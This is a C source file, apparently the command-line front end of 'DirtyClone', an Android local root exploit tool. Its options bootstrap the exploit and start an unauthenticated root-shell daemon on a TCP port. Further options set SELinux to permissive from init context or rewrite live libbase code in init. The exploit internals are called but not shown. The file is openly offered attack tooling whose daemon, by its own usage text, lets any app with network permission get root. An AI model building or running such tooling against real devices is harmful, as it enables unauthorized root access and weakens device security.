#define _GNU_SOURCE
#include "dc.h"

#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

extern char **environ;

struct opts {
    int help;
    int version;
    int shell;
    int serve;
    int connect_only;
    int oneshot;
    int restore;
    int copy_env;
    int selinux;
    int verbose;
    int port;
    const char *cmd;
    char **rest;
    int rest_argc;
};

static void usage(FILE *f) {
    fprintf(f,
"Usage: dc [options] [command [args...]]\n"
"\n"
"Run a root shell or command through the DirtyClone init relay.\n"
"\n"
"Options:\n"
"  -h, --help              Show this help\n"
"  -V, --version           Show version\n"
"  -s, --shell             Interactive root shell (default with no command)\n"
"  -c, --command CMD       Run CMD through /system/bin/sh -c\n"
"  -S, --serve             Ensure the daemon is running, print its port, exit\n"
"  -C, --connect           Require an existing daemon, never run the exploit\n"
"  -1, --oneshot           Daemon serves one connection, then stops listening\n"
"  -p, --port PORT         Listener port (default %d)\n"
"  -e, --env               Copy caller environment and working directory\n"
"  -z, --selinux           Attempt SELinux permissive from init context\n"
"  -P, --permissive-env    Same as -z -e\n"
"  -r, --restore           Best-effort libbase page restore with verification\n"
"  -v, --verbose           Progress output to stderr\n"
"\n"
"Notes:\n"
"  Options are parsed until --, the first non-option argument, or after -c CMD.\n"
"  The listener has no authentication; any app with INTERNET can connect while\n"
"  the daemon is running. The port is fixed for the current boot once installed.\n"
"  Do not run immediately after boot. --restore rewrites live libbase code and\n"
"  can crash init if an init log happens during the multi-second repair window.\n",
            DC_DEFAULT_PORT);
}

static int parse_long(struct opts *o, int argc, char **argv, int *idx) {
    char *arg = argv[*idx];
    char *eq = strchr(arg, '=');
    char namebuf[64];
    const char *val = NULL;
    if (eq) {
        size_t nl = (size_t)(eq - arg);
        if (nl >= sizeof(namebuf)) return -1;
        memcpy(namebuf, arg, nl);
        namebuf[nl] = '\0';
        val = eq + 1;
    } else {
        if (strlen(arg) >= sizeof(namebuf)) return -1;
        strcpy(namebuf, arg);
    }
    #define FLAG(longname, field) \
        if (strcmp(namebuf, longname) == 0) { \
            if (val) return -1; \
            o->field = 1; \
            return 0; \
        }
    FLAG("--help", help)
    FLAG("--version", version)
    FLAG("--shell", shell)
    FLAG("--serve", serve)
    FLAG("--connect", connect_only)
    FLAG("--oneshot", oneshot)
    FLAG("--env", copy_env)
    FLAG("--selinux", selinux)
    FLAG("--restore", restore)
    FLAG("--verbose", verbose)
    if (strcmp(namebuf, "--permissive-env") == 0) {
        if (val) return -1;
        o->selinux = 1;
        o->copy_env = 1;
        return 0;
    }
    #undef FLAG
    if (strcmp(namebuf, "--command") == 0) {
        if (!val) {
            if (*idx + 1 >= argc) return -1;
            val = argv[++(*idx)];
        }
        o->cmd = val;
        return 2; /* stop option parsing */
    }
    if (strcmp(namebuf, "--port") == 0) {
        if (!val) {
            if (*idx + 1 >= argc) return -1;
            val = argv[++(*idx)];
        }
        if (dc_parse_port(val, &o->port) < 0) return -1;
        return 0;
    }
    return -1;
}

static int parse_short(struct opts *o, int argc, char **argv, int *idx) {
    char *arg = argv[*idx];
    size_t len = strlen(arg);
    for (size_t j = 1; j < len; j++) {
        char c = arg[j];
        const char *val = NULL;
        int takes = 0;
        switch (c) {
        case 'h': o->help = 1; break;
        case 'V': o->version = 1; break;
        case 's': o->shell = 1; break;
        case 'S': o->serve = 1; break;
        case 'C': o->connect_only = 1; break;
        case '1': o->oneshot = 1; break;
        case 'e': o->copy_env = 1; break;
        case 'z': o->selinux = 1; break;
        case 'P': o->selinux = 1; o->copy_env = 1; break;
        case 'r': o->restore = 1; break;
        case 'v': o->verbose = 1; break;
        case 'c':
        case 'p':
            takes = 1;
            if (j + 1 < len) {
                val = arg + j + 1;
            } else {
                if (*idx + 1 >= argc) return -1;
                val = argv[++(*idx)];
            }
            break;
        default:
            return -1;
        }
        if (takes) {
            if (c == 'c') {
                o->cmd = val;
                return 2;
            } else {
                if (dc_parse_port(val, &o->port) < 0) return -1;
            }
            break;
        }
    }
    return 0;
}

static int parse_args(struct opts *o, int argc, char **argv) {
    memset(o, 0, sizeof(*o));
    o->port = DC_DEFAULT_PORT;
    o->rest = calloc((size_t)argc + 1, sizeof(char *));
    if (!o->rest) return -1;
    int stop = 0;
    for (int i = 1; i < argc; i++) {
        char *arg = argv[i];
        if (stop) {
            o->rest[o->rest_argc++] = arg;
            continue;
        }
        if (strcmp(arg, "--") == 0) {
            stop = 1;
            continue;
        }
        if (arg[0] == '-' && arg[1] != '\0') {
            int r;
            if (arg[1] == '-') r = parse_long(o, argc, argv, &i);
            else r = parse_short(o, argc, argv, &i);
            if (r < 0) return -1;
            if (r == 2) stop = 1;
            continue;
        }
        stop = 1;
        o->rest[o->rest_argc++] = arg;
    }
    return 0;
}

static int do_restore(int port) {
    fprintf(stderr,
            "dc: warning: restore rewrites the live libbase page tail byte by byte; "
            "an init log during the multi-second repair can crash init. Keep the device idle.\n");
    int lock = dc_acquire_boot_lock();
    if (lock < 0) {
        dc_warn("cannot acquire restore lock");
        return 1;
    }
    int ret = 1;
    dc_state_t st;
    if (dc_detect_state(&st) < 0 || st.kind == STATE_ERROR) {
        dc_warn("%s", st.detail[0] ? st.detail : "cannot inspect libbase");
        goto out;
    }
    if (st.kind == STATE_CORRUPT) {
        dc_warn("%s", st.detail);
        dc_warn("cannot restore automatically; reboot required");
        goto out;
    }
    if (st.kind == STATE_ORIGINAL) {
        if (dc_check_daemon(port, 500, 1) == 0) {
            dc_vlog("shutting down leftover daemon");
            dc_shutdown_daemon(port);
        }
        printf("nothing to restore: libbase hook is original\n");
        ret = 0;
        goto out;
    }
    if ((uint32_t)port != st.port) {
        dc_warn("live patch uses port %u; rerun with -p %u", st.port, st.port);
        goto out;
    }
    int d = dc_check_daemon(port, 20000, 1);
    if (d == 1) {
        if (!dc_probe_relay()) {
            dc_vlog("daemon is not running; triggering init reap to respawn it");
            if (dc_trigger_init_reap() < 0) {
                dc_warn("fork failed while triggering init");
                goto out;
            }
            if (dc_wait_daemon(port, 20000) < 0) {
                dc_warn("daemon did not start; reboot required");
                goto out;
            }
        } else {
            if (dc_wait_daemon(port, 3000) < 0) {
                dc_warn("hook is patched and @dfi_init is held, but nothing is listening on port %d; reboot required", port);
                goto out;
            }
        }
    } else if (d != 0) {
        dc_warn("port %d is in use by something that is not the DirtyClone daemon", port);
        goto out;
    }
    uint8_t *blob = NULL;
    size_t len = 0;
    if (dc_get_snapshot(port, &blob, &len) < 0) {
        dc_warn("no restore snapshot available from the daemon; reboot to clear the patch");
        goto out;
    }
    if (dc_restore_patch(&st, blob, len) < 0) {
        free(blob);
        dc_warn("restore failed; daemon left running; reboot to clear the patch");
        goto out;
    }
    free(blob);
    dc_shutdown_daemon(port);
    printf("restore complete: libbase hook and cave verified clean\n");
    ret = 0;
out:
    dc_release_boot_lock(lock);
    return ret;
}

int main(int argc, char **argv) {
    if (argc >= 2 && strcmp(argv[1], "--daemon") == 0)
        return dc_daemon_main(argc, argv);

    struct opts o;
    if (parse_args(&o, argc, argv) < 0) {
        dc_warn("invalid option or missing argument (try --help)");
        free(o.rest);
        return 2;
    }
    g_verbose = o.verbose;
    if (o.help) {
        usage(stdout);
        free(o.rest);
        return 0;
    }
    if (o.version) {
        printf("dc %s\n", DC_VERSION);
        free(o.rest);
        return 0;
    }
    if (o.restore) {
        if (o.serve || o.connect_only || o.cmd || o.rest_argc || o.shell || o.oneshot) {
            dc_warn("--restore cannot be combined with other modes or commands");
            free(o.rest);
            return 2;
        }
    } else {
        if (o.serve && o.connect_only) {
            dc_warn("--serve and --connect are mutually exclusive");
            free(o.rest);
            return 2;
        }
        if (o.serve && (o.cmd || o.rest_argc || o.shell)) {
            dc_warn("--serve cannot be combined with a command or --shell");
            free(o.rest);
            return 2;
        }
        if (o.shell && (o.cmd || o.rest_argc)) {
            dc_warn("--shell cannot be combined with a command");
            free(o.rest);
            return 2;
        }
    }

    if (o.restore) {
        int rc = do_restore(o.port);
        free(o.rest);
        return rc;
    }

    if (o.serve) {
        if (dc_bootstrap(o.port, o.selinux, o.oneshot) < 0) {
            free(o.rest);
            return 1;
        }
        printf("%d\n", o.port);
        free(o.rest);
        return 0;
    }

    if (o.connect_only) {
        int d = dc_check_daemon(o.port, 1000, 1);
        if (d != 0) {
            dc_warn("no DirtyClone daemon on port %d", o.port);
            free(o.rest);
            return 1;
        }
        if (o.oneshot && dc_set_oneshot(o.port) < 0) {
            dc_warn("could not enable oneshot mode");
            free(o.rest);
            return 1;
        }
    } else {
        if (dc_bootstrap(o.port, o.selinux, o.oneshot) < 0) {
            free(o.rest);
            return 1;
        }
    }

    char cwd[PATH_MAX];
    cwd[0] = '\0';
    char **env = NULL;
    int env_count = 0;
    if (o.copy_env) {
        if (!getcwd(cwd, sizeof(cwd))) cwd[0] = '\0';
        env = environ;
        for (char **e = env; *e; e++) env_count++;
    }
    const char *req_cwd = o.copy_env ? cwd : NULL;

    int ret;
    if (o.cmd) {
        ret = dc_request_sh(o.port, o.cmd, o.rest, o.rest_argc, req_cwd,
                            env, env_count, o.verbose);
    } else if (o.rest_argc > 0) {
        ret = dc_request_argv(o.port, o.rest, o.rest_argc, req_cwd,
                              env, env_count, o.verbose);
    } else {
        ret = dc_run_interactive(o.port, req_cwd, env, env_count, o.verbose);
    }
    free(o.rest);
    return ret;
}
